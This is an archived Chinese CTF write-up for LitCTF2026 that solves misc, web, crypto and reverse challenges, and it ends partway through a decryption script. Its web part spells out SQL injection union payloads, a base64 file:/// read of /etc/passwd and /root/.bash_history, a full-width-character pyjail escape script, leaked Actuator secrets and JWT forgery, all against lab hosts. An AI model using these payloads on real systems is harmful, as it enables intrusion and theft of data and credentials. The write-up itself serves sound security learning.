---
title: LitCTF Writeup
author: joke
blog_name: joke的小世界
blog_url: https://simple9656.github.io/
source_url: https://simple9656.github.io/2026/05/25/LitCTF-Writeup
published_at: '2026-05-25'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- LitCTF
- ctf
summary: LitCTF Writeup –NinaSecMisc[LitCTF2026] lit_lsb_base641组委会发来一张花花绿绿的 PNG，标题里写着三个字母：LSB。这和「崂山煲」可没关系——它指的是 最低有效位（Least
  Significant Bit） 隐写。 提示lsb，用stegsolve解决： 有个b...
license: 版权归原作者所有
content_hash: sha256:926d7cbd133e5941e0e39aba7c6697a0256fe469514c45b9b72ea20f53262602
---

> **原文标题**：LitCTF Writeup
> **作者 / 博客**：joke（[joke的小世界](https://simple9656.github.io/)）
> **原文链接**：<https://simple9656.github.io/2026/05/25/LitCTF-Writeup>
> **发布日期**：2026-05-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# LitCTF Writeup –NinaSec

## Misc

### [LitCTF2026] lit_lsb_base64

```
组委会发来一张花花绿绿的 PNG，标题里写着三个字母：LSB。这和「崂山煲」可没关系——它指的是 最低有效位（Least Significant Bit） 隐写。
```

提示lsb，用stegsolve解决：

![image-20260523124359925](./images/01.webp)

有个base64，解码一下就是flag:

![image-20260523124505667](./images/02.webp)

flag:

```
LitCTF{lsb_1s_fun_w1th_b4s3_64}
```

### [LitCTF2026] lit_rush_qr

题目描述：

```
附件里有一个「闪得很快」的 GIF。有人说自己好像瞥见了 二维码 的一角，但怎么也扫不出来……
```

gif先分解帧:

![image-20260523124748568](./images/03.webp)

![image-20260523124808481](./images/04.webp)

发现缺定位符的二维码，加两个定位符：

![image-20260523124848537](./images/05.webp)

然后一个一个扫就行了：

![image-20260523125504987](./images/06.webp)

flag:

```
LitCTF{qr_h1gh_3rr_c0r_r3c0v3ry}
```

### [LitCTF2026] lit_sstv

题目描述：

```
你收到一段奇怪的 WAV：听起来像老式调制解调器或短波噪声。它其实不是「坏掉的音频」，而是一种把 图片编码进声音 的协议——SSTV（慢扫描电视）。
```

sstv题，本地不知道是不是声卡的原因，没扫出来，用在线网站：

<https://sstv-decoder.mathieurenaud.fr/>

![image-20260523130856934](./images/07.webp)

拿到flag:

```
LitCTF{sstv_p4t13nc3}
```

### [LitCTF2026] lit_welcome

题目描述：

lsb通道里发现：

![](./images/08.png)

得到flag:

```
LitCTF{w3lc0m3_t0_m1sc_w0rld}
```

### [LitCTF2026] lit_pyjail_reader

题目描述：

```
ez_jail
```

看源码：

```
alphabet = string.ascii_uppercase
challenge = "".join(secrets.choice(alphabet) for _ in range(8))
conn.sendall(
    f"Please enter the reverse of '{challenge}' to continue: ".encode()
)
ans = recv_line(conn)
if ans != challenge[::-1]:
    conn.sendall(b"Wrong reverse string. Bye.\n")
    return
```

第一步的翻转，把字符串反转一下就行。

```
def safe_read(path: str) -> str:
    p = path.strip()
    if not p or p.startswith("-") or "\x00" in p:
        raise ValueError("invalid path")
    with open(p, "r", errors="replace") as f:
        return f.read(MAX_FILE)
```

只ban了空字符串，以 `-` 开头，含有\x00。

然后就nc连一下：

![image-20260523133431654](./images/09.webp)

flag为：

```
flag{4dlsaahi-woeb-4hn-8yds-ywdqzbiackvbt}
```

### [LitCTF2026] lit_pyjail_unicode

题目描述：

```
ezjail_2
```

看源码：

```
conn.sendall(
    b"=== LitCTF pyjail unicode ===\n"
    b"Send ONE line of Python. It will be eval() with full __builtins__.\n"
    b"ASCII blacklist applies to your *source text* (see attachment jail.py).\n"
    b"Goal: read /flag and get its str content.\n> "
)
```

额先看ban了什么吧：

```
BANNED = re.compile(
    r"\bimport\b|\bexec\b|\beval\b|\bopen\b|\bcompile\b|\bglobals\b|\blocals\b|__|"
    r"\bgetattr\b|\bsetattr\b|\bdelattr\b|\bvars\b|\bbreakpoint\b|\binput\b|"
    r"\bsubprocess\b|\bpty\b|os\.|sys\.|\bposix\b",
    re.IGNORECASE,
)

def banned(raw: str) -> bool:
    if "\\u" in raw or "\\U" in raw or "\\x" in raw:
        return True
    return BANNED.search(raw) is not None
```

ban了

```
open('/flag').read()
eval('1')
__import__('os')
```

这题考的是unicode，所以我就尝试是全角字符：

刚好绕过了open那个被Ban的限制。

直接写个远端交互脚本吧（因为我发现把全角直接复制进命令行会报错）

![image-20260523140049229](./images/10.webp)

```
import socket

HOST = "challenge.cyclens.tech"
PORT = 31037
PAYLOAD = "ｏｐｅｎ('/flag').read()\n".encode("utf-8")

with socket.create_connection((HOST, PORT)) as s:
    print(s.recv(4096).decode("utf-8", "replace"), end="")
    s.sendall(PAYLOAD)
    print(s.recv(4096).decode("utf-8", "replace"), end="")
```

如果我这个脚本里的全角字符有问题，可以去[https://tool.ip138.com/characterchange/把open先转换成全角然后放进脚本里。](https://tool.ip138.com/characterchange/%E6%8A%8Aopen%E5%85%88%E8%BD%AC%E6%8D%A2%E6%88%90%E5%85%A8%E8%A7%92%E7%84%B6%E5%90%8E%E6%94%BE%E8%BF%9B%E8%84%9A%E6%9C%AC%E9%87%8C%E3%80%82)

## Web

### [LitCTF2026] lit_ezsql

题目描述：

```
注注注！
```

先尝试几个数字看看：

![image-20260523140402697](./images/11.webp)

![image-20260523140436727](./images/12.webp)

![image-20260523140446534](./images/13.webp)

先尝试宽字节布尔注入：

```
%df%27 or 1=1#
```

![image-20260523142648948](./images/14.webp)

OK拿到注入点了，先用 `order by` 探测列数：

```
1%df%27 order by 5#
```

![image-20260523142954371](./images/15.webp)

继续测：

```
1%df%27 order by 6#
```

![image-20260523143034247](./images/16.webp)

说明有5列。

开始union联合查询：

```
-1%df%27 union select 1,2,3,4,5#
```

![image-20260523143129998](./images/17.webp)

从前面可以看的出来第二列回显是最稳定的，所以用第二列来爆库名：

```
-1%df%27 union select 1,database(),3,4,5#
```

![image-20260523143317179](./images/18.webp)

爆出来一个ezsql继续爆表名：

```
-1%df%27 union select 1,group_concat(table_name),3,4,5 from information_schema.tables where table_schema=database()#
```

![image-20260523143412543](./images/19.webp)

爆出来flag_store了现在要查看这个表的子段了：

```
-1%df%27 union select 1,group_concat(column_name),3,4,5 from information_schema.columns where table_schema=database() and table_name=0x666c61675f73746f7265#
```

![image-20260523143517782](./images/20.webp)

好了，读flag吧：

```
-1%df%27 union select 1,group_concat(id,0x3a,flag),3,4,5 from flag_store#
```

![image-20260523143558647](./images/21.webp)

flag为：

```
flag{clvtdgbg-y70k-4nj-8hjm-g1du99p3n1xxe}
```

### [LitCTF2026] Northbridge Document Hub

题目描述：

```
Northbridge 文档中心接入了 kkFileView 兼容的文件预览网关。
研究员账号已开放，试着从解析缓存里找到本季度财务归档中的 flag
```

源码里有个js文件：

![image-20260523144557188](./images/22.webp)

账密就是 `researcher / Research#2026`

路径是 `/kkfileview/getCorsFile`，参数名是 `urlPath`

先登录：

![image-20260523144720922](./images/23.webp)

题目说从缓存中找flag,home界面直接明示：/opt/kkfileview/cache/parsed这个缓存目录。

接下来就要搞明白这个urlpath到底是怎么传的。

这道题其实就是“给它一个路径，它帮你取文件内容”的接口。题目又明确提到“kkFileView 兼容预览网关”和“解析缓存”，所以自然会怀疑这里存在文件读取。

根据渗透的思路，/etc/passwd能想得到，本地文件读取，当然直接用这个路径也进不去，需要做些修饰绕过一下。

把 `file:///etc/passwd` 先做 Base64，再放进 `urlPath`，接口就会正常返回文件内容。

也就是ZmlsZTovLy9ldGMvcGFzc3dk

访问：

```
/kkfileview/getCorsFile?urlPath=ZmlsZTovLy9ldGMvcGFzc3dk
```

得到一个passwd文件：

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
```

这个是为后面铺垫的，只是为了证明这个绕过有效。

虽然首页里提到了 `finance_2026q1.xlsx`，但直接去猜缓存中文件名不一定好猜。

既然是缓存文件，就试试：

```
file:///root/.bash_history
```

它的 Base64 为：

```
ZmlsZTovLy9yb290Ly5iYXNoX2hpc3Rvcnk=
```

就是：

```
/kkfileview/getCorsFile?urlPath=ZmlsZTovLy9yb290Ly5iYXNoX2hpc3Rvcnk=
```

得到：

```
cd /opt/kkfileview/bin
./startup.sh --cache.dir=/opt/kkfileview/cache/parsed
java -jar kkFileView.jar --cache.dir=/opt/kkfileview/cache/parsed --forceUpdatedCache=true
cp /opt/kkfileview/cache/parsed/q1_finance_report_2026.zip /tmp/q1_finance_report_2026.zip
```

前面那些路径说实话猜出来的路径，只不过比较常见，也是试出来可读罢了。

好的，这个暴露出来：我们要找的财务归档文件是 `q1_finance_report_2026.zip`

它就放在 `/opt/kkfileview/cache/parsed/` 。

继续：

```
file:///opt/kkfileview/cache/parsed/q1_finance_report_2026.zip
```

```
ZmlsZTovLy9vcHQva2tmaWxldmlldy9jYWNoZS9wYXJzZWQvcTFfZmluYW5jZV9yZXBvcnRfMjAyNi56aXA=
```

```
/getCorsFile?urlPath=ZmlsZTovLy9vcHQva2tmaWxldmlldy9jYWNoZS9wYXJzZWQvcTFfZmluYW5jZV9yZXBvcnRfMjAyNi56aXA=
```

拿到一个压缩包，拿到flag:

![image-20260523150658691](./images/24.webp)

flag为：

```
flag{3tfvqu1p-ibun-4nk-8rne-s1oj1khtnvt0g}
```

### [LitCTF2026] 华辰企业服务运营平台

题目描述：

```
某客服工单系统上线后，保留了大量运维与调试能力。
你需要从系统暴露面和服务器中收集关键信息，完成权限突破并还原完整 flag
```

先全部点一下，登录和工作台跳到的都是登录界面

dirsearch扫一下：

![image-20260523154057019](./images/25.webp)

访问：/actuator

返回一堆json:

```
{"_links":{"self":{"href":"http://challenge.cyclens.tech:31171/actuator","templated":false},"beans":{"href":"http://challenge.cyclens.tech:31171/actuator/beans","templated":false},"caches":{"href":"http://challenge.cyclens.tech:31171/actuator/caches","templated":false},"caches-cache":{"href":"http://challenge.cyclens.tech:31171/actuator/caches/{cache}","templated":true},"health":{"href":"http://challenge.cyclens.tech:31171/actuator/health","templated":false},"health-path":{"href":"http://challenge.cyclens.tech:31171/actuator/health/{*path}","templated":true},"info":{"href":"http://challenge.cyclens.tech:31171/actuator/info","templated":false},"conditions":{"href":"http://challenge.cyclens.tech:31171/actuator/conditions","templated":false},"configprops":{"href":"http://challenge.cyclens.tech:31171/actuator/configprops","templated":false},"env-toMatch":{"href":"http://challenge.cyclens.tech:31171/actuator/env/{toMatch}","templated":true},"env":{"href":"http://challenge.cyclens.tech:31171/actuator/env","templated":false},"loggers":{"href":"http://challenge.cyclens.tech:31171/actuator/loggers","templated":false},"loggers-name":{"href":"http://challenge.cyclens.tech:31171/actuator/loggers/{name}","templated":true},"heapdump":{"href":"http://challenge.cyclens.tech:31171/actuator/heapdump","templated":false},"threaddump":{"href":"http://challenge.cyclens.tech:31171/actuator/threaddump","templated":false},"metrics":{"href":"http://challenge.cyclens.tech:31171/actuator/metrics","templated":false},"metrics-requiredMetricName":{"href":"http://challenge.cyclens.tech:31171/actuator/metrics/{requiredMetricName}","templated":true},"scheduledtasks":{"href":"http://challenge.cyclens.tech:31171/actuator/scheduledtasks","templated":false},"mappings":{"href":"http://challenge.cyclens.tech:31171/actuator/mappings","templated":false}}}
```

这道题大概就是通过 Actuator 读取敏感配置、环境变量、路由信息，甚至进一步找出权限绕过点。

访问：/actuator/env

```
{"activeProfiles":[],"propertySources":[{"name":"server.ports","properties":{"local.server.port":{"value":8080}}},{"name":"servletContextInitParams","properties":{}},{"name":"systemProperties","properties":{"java.runtime.name":{"value":"OpenJDK Runtime Environment"},"java.protocol.handler.pkgs":{"value":"org.springframework.boot.loader"},"sun.boot.library.path":{"value":"/opt/java/openjdk/lib/amd64"},"java.vm.version":{"value":"25.492-b09"},"java.vm.vendor":{"value":"Temurin"},"java.vendor.url":{"value":"https://adoptium.net/"},"path.separator":{"value":":"},"java.vm.name":{"value":"OpenJDK 64-Bit Server VM"},"file.encoding.pkg":{"value":"sun.io"},"user.country":{"value":"US"},"sun.java.launcher":{"value":"SUN_STANDARD"},"sun.os.patch.level":{"value":"unknown"},"PID":{"value":"1"},"java.vm.specification.name":{"value":"Java Virtual Machine Specification"},"user.dir":{"value":"/opt/app"},"java.runtime.version":{"value":"1.8.0_492-b09"},"java.awt.graphicsenv":{"value":"sun.awt.X11GraphicsEnvironment"},"java.endorsed.dirs":{"value":"/opt/java/openjdk/lib/endorsed"},"os.arch":{"value":"amd64"},"java.io.tmpdir":{"value":"/tmp"},"line.separator":{"value":"\n"},"java.vm.specification.vendor":{"value":"Oracle Corporation"},"os.name":{"value":"Linux"},"sun.jnu.encoding":{"value":"UTF-8"},"spring.beaninfo.ignore":{"value":"true"},"java.library.path":{"value":"/usr/java/packages/lib/amd64:/usr/lib64:/lib64:/lib:/usr/lib"},"java.specification.name":{"value":"Java Platform API Specification"},"java.class.version":{"value":"52.0"},"sun.management.compiler":{"value":"HotSpot 64-Bit Tiered Compilers"},"os.version":{"value":"7.0.2-4-pve"},"user.home":{"value":"/root"},"catalina.useNaming":{"value":"false"},"user.timezone":{"value":"Etc/UTC"},"java.awt.printerjob":{"value":"sun.print.PSPrinterJob"},"file.encoding":{"value":"UTF-8"},"java.specification.version":{"value":"1.8"},"catalina.home":{"value":"/tmp/tomcat.8080.8345083766926613318"},"java.class.path":{"value":"/opt/app/app.jar"},"user.name":{"value":"root"},"java.vm.specification.version":{"value":"1.8"},"sun.java.command":{"value":"******"},"java.home":{"value":"/opt/java/openjdk"},"sun.arch.data.model":{"value":"64"},"user.language":{"value":"en"},"java.specification.vendor":{"value":"Oracle Corporation"},"awt.toolkit":{"value":"sun.awt.X11.XToolkit"},"java.vm.info":{"value":"mixed mode"},"java.version":{"value":"1.8.0_492"},"java.ext.dirs":{"value":"/opt/java/openjdk/lib/ext:/usr/java/packages/lib/ext"},"sun.boot.class.path":{"value":"/opt/java/openjdk/lib/resources.jar:/opt/java/openjdk/lib/rt.jar:/opt/java/openjdk/lib/sunrsasign.jar:/opt/java/openjdk/lib/jsse.jar:/opt/java/openjdk/lib/jce.jar:/opt/java/openjdk/lib/charsets.jar:/opt/java/openjdk/lib/jfr.jar:/opt/java/openjdk/classes"},"java.awt.headless":{"value":"true"},"java.vendor":{"value":"Temurin"},"catalina.base":{"value":"/tmp/tomcat.8080.8345083766926613318"},"java.specification.maintenance.version":{"value":"6"},"file.separator":{"value":"/"},"java.vendor.url.bug":{"value":"https://github.com/adoptium/adoptium-support/issues"},"sun.io.unicode.encoding":{"value":"UnicodeLittle"},"sun.cpu.endian":{"value":"little"},"sun.cpu.isalist":{"value":""}}},{"name":"systemEnvironment","properties":{"PATH":{"value":"/opt/java/openjdk/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin","origin":"System Environment Property \"PATH\""},"KUBERNETES_PORT_443_TCP":{"value":"tcp://10.43.0.1:443","origin":"System Environment Property \"KUBERNETES_PORT_443_TCP\""},"LANGUAGE":{"value":"en_US:en","origin":"System Environment Property \"LANGUAGE\""},"KUBERNETES_PORT_443_TCP_ADDR":{"value":"10.43.0.1","origin":"System Environment Property \"KUBERNETES_PORT_443_TCP_ADDR\""},"KUBERNETES_PORT":{"value":"tcp://10.43.0.1:443","origin":"System Environment Property \"KUBERNETES_PORT\""},"CONTAINER_ENDPOINT":{"value":"challenge.cyclens.tech","origin":"System Environment Property \"CONTAINER_ENDPOINT\""},"LAB_FLAG_PART2":{"value":"r-83b0-lqfywkijejctz}","origin":"System Environment Property \"LAB_FLAG_PART2\""},"JAVA_HOME":{"value":"/opt/java/openjdk","origin":"System Environment Property \"JAVA_HOME\""},"KUBERNETES_PORT_443_TCP_PROTO":{"value":"tcp","origin":"System Environment Property \"KUBERNETES_PORT_443_TCP_PROTO\""},"FLAG":{"value":"flag{cboyej4v-zaqh-4jr-83b0-lqfywkijejctz}","origin":"System Environment Property \"FLAG\""},"KUBERNETES_SERVICE_HOST":{"value":"10.43.0.1","origin":"System Environment Property \"KUBERNETES_SERVICE_HOST\""},"LANG":{"value":"C.UTF-8","origin":"System Environment Property \"LANG\""},"KUBERNETES_SERVICE_PORT":{"value":"443","origin":"System Environment Property \"KUBERNETES_SERVICE_PORT\""},"HOSTNAME":{"value":"ce-dv2nnp0ts2ok","origin":"System Environment Property \"HOSTNAME\""},"LC_ALL":{"value":"en_US.UTF-8","origin":"System Environment Property \"LC_ALL\""},"LAB_SHIRO_KEY_B64":{"value":"R1pDVEZTaGlyb0dDTUtleQ==","origin":"System Environment Property \"LAB_SHIRO_KEY_B64\""},"LAB_SHIRO_ALG_MODE":{"value":"GCM","origin":"System Environment Property \"LAB_SHIRO_ALG_MODE\""},"CONTAINER_PORT":{"value":"31171","origin":"System Environment Property \"CONTAINER_PORT\""},"KUBERNETES_PORT_443_TCP_PORT":{"value":"443","origin":"System Environment Property \"KUBERNETES_PORT_443_TCP_PORT\""},"JAVA_VERSION":{"value":"jdk8u492-b09","origin":"System Environment Property \"JAVA_VERSION\""},"PWD":{"value":"/opt/app","origin":"System Environment Property \"PWD\""},"KUBERNETES_SERVICE_PORT_HTTPS":{"value":"443","origin":"System Environment Property \"KUBERNETES_SERVICE_PORT_HTTPS\""},"SHLVL":{"value":"0","origin":"System Environment Property \"SHLVL\""},"HOME":{"value":"/root","origin":"System Environment Property \"HOME\""}}},{"name":"applicationConfig: [classpath:/application.yml]","properties":{"server.port":{"value":8080,"origin":"class path resource [application.yml]:2:9"},"server.servlet.session.timeout":{"value":"30m","origin":"class path resource [application.yml]:5:16"},"spring.application.name":{"value":"support-center","origin":"class path resource [application.yml]:9:11"},"spring.thymeleaf.cache":{"value":false,"origin":"class path resource [application.yml]:11:12"},"lab.shiro.key-b64":{"value":"R1pDVEZTaGlyb0dDTUtleQ==","origin":"class path resource [application.yml]:15:14"},"lab.shiro.alg-mode":{"value":"GCM","origin":"class path resource [application.yml]:16:15"},"lab.flag.part2":{"value":"r-83b0-lqfywkijejctz}","origin":"class path resource [application.yml]:18:12"},"management.server.port":{"value":8080,"origin":"class path resource [application.yml]:22:11"},"management.endpoints.web.base-path":{"value":"/actuator","origin":"class path resource [application.yml]:25:18"},"management.endpoints.web.exposure.include":{"value":"*","origin":"class path resource [application.yml]:27:18"},"management.endpoints.web.exposure.exclude":{"value":"gateway,shutdown","origin":"class path resource [application.yml]:28:18"},"management.endpoint.health.show-details":{"value":"always","origin":"class path resource [application.yml]:31:21"},"management.endpoint.env.show-values":{"value":"always","origin":"class path resource [application.yml]:33:20"},"management.endpoint.configprops.show-values":{"value":"always","origin":"class path resource [application.yml]:35:20"},"management.endpoint.heapdump.enabled":{"value":true,"origin":"class path resource [application.yml]:37:16"}}}]}
```

好吧不扯多的了，这里面就有flag,hhh:

![image-20260523154513517](./images/26.webp)

flag为：

```
flag{cboyej4v-zaqh-4jr-83b0-lqfywkijejctz}
```

### [LitCTF2026] lit_ezssti

题目描述：

```
缺什么补什么（x
```

先尝试几个常见的：

![image-20260523154940749](https://cdn.jsdelivr.net/gh/simple9656/phpto@main/images/image-20260523154940749.png)

![image-20260523154959832](./images/27.webp)

![image-20260523155016585](./images/28.webp)

呜呜呜不要拦我。

![image-20260523155047743](./images/29.webp)

![image-20260523155141142](./images/30.webp)

嘶居然没拦。试试Mako的代码块语法：

![image-20260523155244061](./images/31.webp)

OK这个不拦，去读文件（中间尝试的比较多就不赘述了）:

![image-20260523155358242](./images/32.webp)

flag 文件就在 /flag，但是直接读会被拦：

![image-20260523155510958](./images/33.webp)

我们采用不写 `popen(...).read()`，而是改成 `getattr(...,'read')()`，绕过点号过滤,先在 `<%! ... %>` 里导入 `popen`。

![image-20260523155627711](./images/34.webp)

拿到flag:

```
flag{npzfyxxr-z88c-4z1-8yi8-bs2rqdvbbidyx}
```

### [LitCTF2026] lit_reverse_my_web

题目描述：

```
Web手也要会逆向么喵？
```

先注册登录一下：

![image-20260523171946671](./images/35.webp)

![image-20260523172001712](./images/36.webp)

进去后归档中心就是/flag路径：

![image-20260523172043978](./images/37.webp)

![image-20260523172051157](./images/38.webp)

![image-20260523172245452](./images/39.webp)

有jwt，康康：

![image-20260523172344296](./images/40.webp)

密钥用hashcat爆过，爆不出来，先去附件那个go文件里找点线索：

因为go文件放入IDA太庞大了，用AI梭了一下。

对话截图：

![image-20260523175002248](./images/41.webp)

![image-20260523175021636](./images/42.webp)

![image-20260523175102453](./images/43.webp)

对这个程序做最基础的字符串和符号检查，很快能看到一些非常有用的名字：

```
main.(*app).signJWT
main.(*app).parseToken
main.(*app).handleFlag
reverseMyWeb/internal/jwtsecret.Key
reverseMyWeb/internal/jwtsecret.encKey
```

这说明：

1. 程序没有去掉 Go 符号
2. JWT 签发、JWT 解析、`/flag` 处理函数都能直接定位
3. 还存在一个专门放 JWT 密钥的模块 `jwtsecret`

光看这些名字，其实题目思路已经很清楚了：

- `signJWT` 负责签发用户登录后的 token
- `parseToken` 负责校验 token
- `jwtsecret.encKey` 很可能是被“简单加密”后的签名密钥

拿一个正常用户登录后得到的 JWT，拆出前两段：

```
header.payload
```

再拿程序里后面恢复出来的密钥去本地重算 HMAC-SHA256，结果和站点发下来的签名完全一致。

这一步说明：

1. 签名算法就是普通的 `HS256`
2. 只要能恢复出密钥，就能百分百伪造管理员 token

定位 `encKey`，发现它是一个 32 字节密钥材料

运行时读内存或者静态读全局变量都能看到：`reverseMyWeb/internal/jwtsecret.encKey` 对应的是一段长度为 `0x20` 的字节数组，也就是 32 字节。

其中真正关键的 32 字节内容如下：

```
28 17 2d 05 68 6a 68 6c 05 36 33 2e 39 2e 3c 05
30 2d 2e 05 29 3f 39 28 3f 2e 05 31 3f 23 7b 7b
```

把它按字节拿出来以后，最先应该做的不是上复杂算法，而是先试最常见的轻量混淆：

- 单字节异或
- 加减偏移
- 倒序
- Base64 / Hex 编码误导

把每个字节都异或 `0x5a`，得到：

```
rMw_2026_litctf_jwt_secret_key!!
```

解密钥脚本：

```python
enc = bytes.fromhex("28172d05686a686c0536332e392e3c05302d2e05293f39283f2e05313f237b7b")
key = bytes(b ^ 0x5a for b in enc)
print(key.decode()
```

OK，拿到密钥了就可以伪造jwt了

![image-20260523174755946](./images/44.webp)

把role改成admin生成新的token。

改cookie里的token拿到flag:

![image-20260523174910983](./images/45.webp)

flag为：

```
flag{crordl3y-ydyw-4ux-8gdx-zfuodqtk0fjqz}
```

## Crypto

### [LitCTF2026] lit_xor_two_story

题目描述：

```
某同学用 同一串随机密钥流 k 对两条长度均为 40 字节的明文做异或「流密码」加密，却忘记了一次一密的基本要求：密钥绝不能复用。
```

OTP密钥重用

当两条明文 M1 和 M2 使用相同的密钥流 K 加密时，密文分别为：

![image-20260523151915934](./images/46.webp)

如果我们计算两个密文的异或，密钥流 $K$ 会被抵消：

![image-20260523151946549](./images/47.webp)

已知其中一条明文 $M_2$，我们可以直接还原出 $M_1$：

![image-20260523152024446](./images/48.webp)

脚本：

```
c1 = bytes.fromhex("5f70a847ce12759e156e3cad1aa9530a119386a02ffc1c31bf14ab7a0a82ccc108f8476f75c98a28")
c2 = bytes.fromhex("5f70a847ce123cc153283ca710ae7f042b8490a238eb2228970fad6a2694f2985dc5557e69e5f474")
m2 = b"litctf2026_xor_keystream_reuse_40bytes!!"

m1_xor_m2 = bytes(a ^ b for a, b in zip(c1, c2))

m1 = bytes(a ^ b for a, b in zip(m1_xor_m2, m2))

print(f"Flag: {m1.decode()}")
```

![image-20260523152051005](./images/49.webp)

flag:

```
litctf{otp_reuse_never_twice_same_key__}
```

### [LitCTF2026] lit_elgamal_handshake

题目描述：

```
服务端打印了 ElGamal 私钥 x，这是一次典型的「调试产物泄露」。
```

ElGamal 解密原理:

![](./images/50.webp)

然后用私钥解密即可。

脚本：

```
from Crypto.Util.number import long_to_bytes

p = 9000784855376359808051354825193962042770028561343848432778443672755982397391267124312572697249531643069409873722736348916207732622884411596948807031140651
c1 = 5245857426274383693193378669425243235151460522527004924092730024427525619244222247576829782077334810173274945751493387545849499010408499951268967774043627
c2 = 6059939492718262451327758167005534191200936922719178843825888167191062504030471358635203794720371216217447404436172970111033824674731063386612549785069654
x = 633366293219022684108628483753423657477324253833657141033762971761747669344649667887002347907882241246119223126492863291886751205505360049793728851371884

s = pow(c1, x, p)

m = (c2 * pow(s, -1, p)) % p

flag = long_to_bytes(m)
print(flag.decode())
```

![image-20260523152509462](./images/51.webp)

flag为：

```
litctf{elgamal_leak_makes_happy_decrypt}
```

### [LitCTF2026] lit_rsa_neighbor

题目描述：

```
密钥生成脚本选了一个随机素数 p，然后对 p 连续调用多次「下一个素数」，得到 q，再令 (n=pq)。直觉上 (p) 与 (q) 仍然相差不大——这会让 费马分解 在普通笔记本上也可行。
```

![](./images/52.webp)

脚本：

```
import gmpy2
from Crypto.Util.number import long_to_bytes

n = 139637440016232025690294457609899605991056011052010466558411851317943636600860419882966079629826706361935550982744312593243181819999590825159611186779613601241742349986440676188542381451066058816661317621009248513651083772907520139375108426466691332559612971244160246310746215067136490772061317571744230078911
c = 81172369642931859390486697024961350889751244109623802937988620847486863147682579984823958801948701482096140632580173113959531836503723522945335985723867818778699337807630592078265626995722998378992215523352858561923474395550395284015986525513984910021995657780411466237306614109262460764382539311725297619429
e = 65537

x = gmpy2.isqrt(n) + 1
while True:
    y2 = x*x - n
    y = gmpy2.isqrt(y2)
    if y*y == y2:
        p = x - y
        q = x + y
        break
    x += 1

print(f"分解成功: \np = {p}\nq = {q}")

phi = (p - 1) * (q - 1)
d = pow(e, -1, phi)
m = pow(c, d, n)

print(f"Flag: {long_to_bytes(m).decode()}")
```

![image-20260523152915550](./images/53.webp)

flag为：

```
litctf{rsa_fermat_finds_close_primes}
```

### [LitCTF2026] lit_tiny_key_aes

题目描述：

```
运维政策规定 AES-128-ECB 密钥的前 13 个字节固定为可读前缀 LitCTF2026!!!，只有末尾 3 个字节由终端随机生成。密钥空间过小，不适合对抗离线枚举。
```

题目提供了一段 Python 加密脚本和一段 AES-128-ECB 模式加密的密文。

```
KEY_PREFIX = b"LitCTF2026!!!"  # 13 bytes
key = KEY_PREFIX + UNKNOWN_KEY_SUFFIX  # 16 bytes
```

AES-128 的密钥长度为 16 字节。由于前 13 个字节被硬编码固定，真正的未知变量 `UNKNOWN_KEY_SUFFIX` 只有 3 个字节。

不多说了暴力破解吧。

脚本：

```
import sys
from Crypto.Cipher import AES

c = b"\x0c\xdb'`\xc91\xf7\x05\x91+\x0fM\xed\xbc\x9b\xf1\xd8D\xcd\xfd\x0c\xb9\xb6\xb2J<\x86\x19\x06K\xb3\xa2\xa4\x18\x87<v\xac\x1bbu#\xaa\xb5I\x7f\xd8\xd3"
KEY_PREFIX = b"LitCTF2026!!!"
for i in range(16777216):

    key = KEY_PREFIX + i.to_bytes(3, 'big')
    cipher = AES.new(key, AES.MODE_ECB)

    pt = cipher.decrypt(c)

    if b"litctf" in pt.lower():

        pad_len = pt[-1]
        if 1 <= pad_len <= 16 and pt[-pad_len:] == bytes([pad_len]) * pad_len:
            clean_pt = pt[:-pad_len]
        else:
            clean_pt = pt

        print(f"\n[+] 爆破成功")
        print(f"[+] 密钥 (Hex): {key.hex()}")
        print(f"[+] Flag: {clean_pt.decode('utf-8', errors='ignore')}")

    if i % 2000000 == 0 and i > 0:
        print(f"[*] 进度: 已检查 {i} 个密钥...")
```

![image-20260523153407736](./images/54.webp)

flag为：

```
litctf{aes_tiny_brut3_for_the_win!}
```

## Reverse

### [LitCTF2026] lit_rc4_variant

题目描述：

```
程序实现一种 64 字节状态 的流密码式异或：初始化与 RC4 类似但模 64，且输出字节与 S[v7] + S[v10]（模 256）异或——与「标准 RC4 输出 S[(S[i]+S[j])&255]」不同。密钥为 ASCII 字符串，放在 .rdata。
```

拖进IDA：

![image-20260523153918915](./images/55.webp)

前几个都是比较关键的字符串。

先看main函数：

![image-20260523155842877](./images/56.webp)

![image-20260523155855601](./images/57.webp)

输入长度29

密钥就是这个：

![image-20260523160039729](./images/58.webp)

![image-20260523160149567](./images/59.webp)

就是之前字符串里的：{=8wNrB}E7v

加密逻辑是：

```
keystream = (S[(S[i] + old_Si) & 0x3f] + S[i]) & 0xff
```

- 状态数组长度是 `64`，所以所有下标都按 `0x3f` 取模
- `old_Si` 指的是交换前保存下来的 `S[i]`
- 最后再和明文或密文做逐字节异或

解密脚本：

```
key = b"lit_rc4_key!"
cipher = bytes([
    0x7b, 0x3d, 0x38, 0x77, 0x4e, 0x72, 0x42, 0x7d, 0x45, 0x37,
    0x76, 0x0f, 0x53, 0x53, 0x4f, 0x66, 0x37, 0x17, 0x75, 0x37,
    0x5f, 0x49, 0x58, 0x72, 0x74, 0x7f, 0x79, 0x1f, 0x3a
])

